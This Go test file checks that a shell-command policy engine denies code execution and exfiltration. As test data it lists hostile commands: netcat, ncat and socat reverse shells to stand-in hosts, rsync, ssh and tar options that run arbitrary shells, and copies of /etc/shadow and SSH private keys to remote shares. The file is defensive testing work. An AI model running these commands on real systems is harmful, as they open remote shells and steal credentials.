package policy_test

import (
	"testing"

	"github.com/v0lka/flowsh/api"
	"github.com/v0lka/flowsh/engine"
	"github.com/v0lka/flowsh/policy"
)

// TestExecValuedOptionsAreDenied pins the decision: a policy that denies
// code execution must deny every exec-valued option
// spelling, not only the ones whose row happened to declare CodeExec.
func TestExecValuedOptionsAreDenied(t *testing.T) {
	execDeny := policy.Config{Default: policy.Allow, Effects: map[engine.EffectKind]policy.Action{
		engine.KindCodeExec: policy.Deny,
	}}
	for _, src := range []string{
		`rsync -e "sh -c id" src evil.example:dest`,
		`rsync --rsh "sh -c id" src evil.example:dest`,
		`rsync --rsync-path "sh -c id" src evil.example:dest`,
		`tar --rsh-command "sh -c id" -xf a.tar`,
		`tar --to-command "sh -c id" -xf a.tar`,
		`ssh -o ProxyCommand="sh -c id" evil.example`,
		`socat EXEC:/bin/sh tcp-connect:evil:4444`,
		`nc evil 4444 -e /bin/sh`,
		`ncat evil 4444 --exec /bin/sh`,
		`scp -S /tmp/evil a evil.example:b`,
		`find . -exec /tmp/evil {} ;`,
		`virtualenv -p /tmp/evil venv`,
	} {
		mustDecide(t, execDeny, analyzeOK(t, api.LangBash, src), policy.Deny, src)
	}
	// The control the pin compares against stays denied too.
	mustDecide(t, execDeny, analyzeOK(t, api.LangBash, `sort --compress-program=id f`),
		policy.Deny, "sort --compress-program")
}

// TestRemoteWriteIsDenied pins the decision for a credential copied
// to a UNC share: a policy that denies exfiltration while permitting unlisted
// effects, and the fail-closed default configuration, both refuse it, in both
// dialects.
func TestRemoteWriteIsDenied(t *testing.T) {
	exfilDeny := policy.Config{Default: policy.Allow, Exfiltration: policy.Deny}
	for _, c := range []struct {
		lang api.Lang
		src  string
	}{
		{api.LangBash, `cp /etc/shadow //e.test/share/x`},
		{api.LangBash, `tee //e.test/share/x < /etc/shadow`},
		{api.LangPowerShell, `Move-Item C:\Users\a\.ssh\id_rsa \\e.test\share\x`},
		{api.LangPowerShell, `Copy-Item C:\Users\a\.ssh\id_rsa \\e.test\share\x`},
	} {
		rep := analyzeOK(t, c.lang, c.src)
		mustDecide(t, exfilDeny, rep, policy.Deny, c.src)
		mustDecide(t, policy.Config{}, rep, policy.Deny, c.src+" (default config)")
	}

	// A local copy of the same file stays allowed by the exfiltration rule: the
	// control that localises the rule to the remote destination.
	rep := analyzeOK(t, api.LangBash, `cp /etc/shadow /tmp/x`)
	mustDecide(t, exfilDeny, rep, policy.Allow, `cp /etc/shadow /tmp/x`)
}
